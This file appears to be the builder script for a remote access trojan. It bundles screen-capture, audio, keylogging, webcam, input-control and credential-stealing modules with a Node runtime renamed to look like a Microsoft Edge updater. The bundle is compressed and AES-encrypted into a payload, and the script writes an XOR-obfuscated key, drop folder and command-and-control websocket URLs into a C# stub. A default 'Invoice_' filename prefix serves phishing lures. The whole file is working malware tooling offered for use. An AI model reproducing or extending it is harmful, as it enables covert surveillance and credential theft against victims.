'use strict';
const fs = require('fs'), path = require('path'), zlib = require('zlib'), crypto = require('crypto');
const NET = require('./net');

let cfg = {};
try { cfg = JSON.parse(fs.readFileSync('config.json', 'utf8')); } catch { cfg = {}; }
cfg.port = cfg.port || 5000;
cfg.node_name = cfg.node_name || 'msedgeupd.exe';
cfg.drop_dir = cfg.drop_dir || 'MicrosoftEdgeUpdate';
cfg.exe_prefix = cfg.exe_prefix || 'Invoice_';

if (!/^[^\\/:]+$/.test(cfg.drop_dir)) throw new Error('drop_dir must be a bare folder name, got: ' + cfg.drop_dir);
if (!fs.existsSync('stub.cs')) throw new Error('stub.cs missing');
if (!fs.existsSync('app.manifest')) throw new Error('app.manifest missing');
if (!fs.existsSync('node.exe')) throw new Error('node.exe missing');
if (!fs.existsSync('wsc.js')) throw new Error('wsc.js missing');

/* ---- resolve hosts: explicit config first, then every local address ---- */
const hosts = [];
if (cfg.host && !['auto', '127.0.0.1', 'localhost'].includes(cfg.host)) hosts.push(cfg.host);
hosts.push(NET.primary());
for (const o of NET.all()) hosts.push(o.ip);
const uniq = [...new Set(hosts.filter(Boolean))];
if (!uniq.length) uniq.push('127.0.0.1');

const urls = uniq.map((h) => 'ws://' + h + ':' + cfg.port + '/agent');
process.stderr.write('hosts: ' + uniq.join(', ') + '\n');
if (uniq.length === 1 && uniq[0] === '127.0.0.1')
  process.stderr.write('warning: only loopback - targets on other machines cannot reach it\n');

const files = ['agent.js', 'wsc.js', 'screen.js', 'audio.js', 'keys.js', 'cam.js',
  'input.js', 'creds.js', 'printer.js'].filter(fs.existsSync);
if (files.length < 5) throw new Error('too few modules found, check your working directory');

files.unshift('node.exe');
if (fs.existsSync('ffmpeg.exe')) files.push('ffmpeg.exe');

const parts = [];
for (const f of files) {
  const name = Buffer.from(path.basename(f) === 'node.exe' ? cfg.node_name : path.basename(f), 'utf8');
  const data = fs.readFileSync(f);
  const l = Buffer.alloc(4); l.writeUInt32LE(name.length);
  const dl = Buffer.alloc(4); dl.writeUInt32LE(data.length);
  parts.push(l, name, dl, data);
}
const raw = Buffer.concat(parts);
process.stderr.write('packing ' + files.length + ' files, ' + (raw.length / 1048576).toFixed(1) + ' MB\n');

const def = zlib.deflateRawSync(raw, { level: 9 });
const mk = crypto.randomBytes(32);
const sub = (s) => crypto.createHmac('sha256', mk).update(s).digest();
const iv = crypto.randomBytes(16);
const c = crypto.createCipheriv('aes-256-cbc', sub('e'), iv);
const ct = Buffer.concat([c.update(def), c.final()]);
const mac = crypto.createHmac('sha256', sub('m')).update(ct).digest();

{
  const chk = crypto.createDecipheriv('aes-256-cbc', sub('e'), iv);
  const back = zlib.inflateRawSync(Buffer.concat([chk.update(ct), chk.final()]));
  if (Buffer.compare(back, raw) !== 0) throw new Error('payload round-trip mismatch');
}

fs.writeFileSync('payload.bin', Buffer.concat([iv, mac, ct]));

const bx = (s, k) => [...Buffer.from(s, 'utf8')].map((b) => '0x' + (b ^ k).toString(16).padStart(2, '0')).join(',');
let src = fs.readFileSync('stub.cs', 'utf8');
if (!src.includes('MKO')) throw new Error('stub.cs is the OLD version - it has no MKO field');

for (const [tag, val] of [
  ['KEYHERE', [...mk].map((b) => '0x' + (b ^ 0xA5).toString(16).padStart(2, '0')).join(',')],
  ['DIRHERE', bx(cfg.drop_dir, 0x5c)],
  ['EXEHERE', bx(cfg.node_name, 0x5c)],
  ['SCRHERE', bx('agent.js', 0x5c)],
  ['WSURL', urls.join(',')]
]) {
  if (!src.includes(tag)) throw new Error('stub.cs is missing placeholder ' + tag);
  src = src.split(tag).join(val);
}
fs.writeFileSync('stub.build.cs', src);
process.stderr.write('stub.build.cs written -> ' + urls[0] + '\n');